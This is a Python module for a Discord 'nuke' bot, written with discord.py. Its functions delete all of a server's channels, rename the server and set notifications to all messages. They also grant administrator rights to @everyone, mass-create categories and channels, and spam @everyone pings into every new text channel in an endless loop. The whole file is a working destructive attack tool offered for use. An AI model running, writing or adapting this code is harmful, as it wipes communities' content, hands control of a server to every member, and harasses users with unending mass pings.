# -*- coding: utf-8 -*-
"""Guild/channel actions for the nuke flow."""
import asyncio

import discord
from colorama import Fore as C


async def wipe_channels(guild):
    for ch in list(guild.channels):
        try:
            await ch.delete()
            print(f"{C.CYAN} [+] Channel '{ch.name}' deleted")
        except Exception as ex:
            print(f"{C.RED} [!] Error deleting channel '{ch.name}': {ex}")


async def post_to_channel(ch, text):
    """Send a message as the bot (allows @everyone ping)."""
    try:
        await ch.send(text, allowed_mentions=discord.AllowedMentions(everyone=True))
        print(f"{C.YELLOW} [+] Message sent to channel '{ch.name}'")
    except discord.Forbidden:
        print(f"{C.RED} [!] No permission to send in channel '{ch.name}'")
    except discord.HTTPException as e:
        if e.status == 429:
            print(f"{C.YELLOW} [!] Rate limit. Retry after {e.retry_after}s.")
        else:
            print(f"{C.RED} [!] Send error in '{ch.name}': {e}")


async def rename_guild(guild, name):
    try:
        await guild.edit(name=name)
        print(f"{C.CYAN} [+] Server name changed to '{name}'")
    except discord.Forbidden:
        print(f"{C.RED} [!] No permission to change server name.")
    except discord.HTTPException as e:
        if e.status == 429:
            print(f"{C.YELLOW} [!] Rate limit. Retry after {e.retry_after}s.")
        else:
            print(f"{C.RED} [!] Error changing name: {e}")


async def set_notifications(guild, level):
    try:
        await guild.edit(default_notifications=level)
        print(f"{C.BLUE} [+] Notifications set to '{level}' for '{guild.name}'")
    except discord.Forbidden:
        print(f"{C.RED} [!] No permission to change notifications.")
    except discord.HTTPException as e:
        if e.status == 429:
            print(f"{C.YELLOW} [!] Rate limit. Retry after {e.retry_after}s.")
        else:
            print(f"{C.RED} [!] Error changing notifications: {e}")


async def grant_everyone_admin(guild, grant):
    role = discord.utils.get(guild.roles, name="@everyone")
    if not role:
        print(f"{C.RED} [!] @everyone role not found.")
        return
    perms = role.permissions
    if grant:
        perms.administrator = True
        try:
            await role.edit(permissions=perms)
            print(f"{C.GREEN} [+] Administrator granted to @everyone.")
        except discord.Forbidden:
            print(f"{C.RED} [!] No permission to edit role.")
        except discord.HTTPException as e:
            if e.status == 429:
                print(f"{C.YELLOW} [!] Rate limit. Retry after {e.retry_after}s.")
            else:
                print(f"{C.RED} [!] Error editing role: {e}")


async def run_full_nuke(guild_id, base_ch_name, new_guild_name, client, msg, set_notif, give_admin, category_amount, channels_per_category, n_voice):
    guild = client.get_guild(guild_id)
    if not guild:
        print(f"{C.RED} [!] Server not found.")
        return

    await rename_guild(guild, new_guild_name)
    if set_notif:
        await set_notifications(guild, discord.NotificationLevel.all_messages)
    if give_admin:
        await grant_everyone_admin(guild, True)

    await wipe_channels(guild)

    per_cat = min(int(channels_per_category), 50)
    n_cats = int(category_amount)
    category_tasks = [guild.create_category_channel(f"{base_ch_name}-{i}") for i in range(1, n_cats + 1)]
    categories = await asyncio.gather(*category_tasks)
    for cat in categories:
        print(f"{C.CYAN} [+] Category '{cat.name}' created")
    text_chs = []
    channel_index = 1
    for cat in categories:
        tasks = [
            guild.create_text_channel(f"{base_ch_name}-{channel_index + k}", category=cat)
            for k in range(per_cat)
        ]
        channel_index += per_cat
        text_chs.extend(await asyncio.gather(*tasks))
    if int(n_voice) > 0:
        await asyncio.gather(*[guild.create_voice_channel(f"{base_ch_name}-{i}") for i in range(1, int(n_voice) + 1)])

    for ch in text_chs:
        print(f"{C.CYAN} [+] Text channel '{ch.name}' created")

    while True:
        await asyncio.gather(*[post_to_channel(c, msg) for c in text_chs])
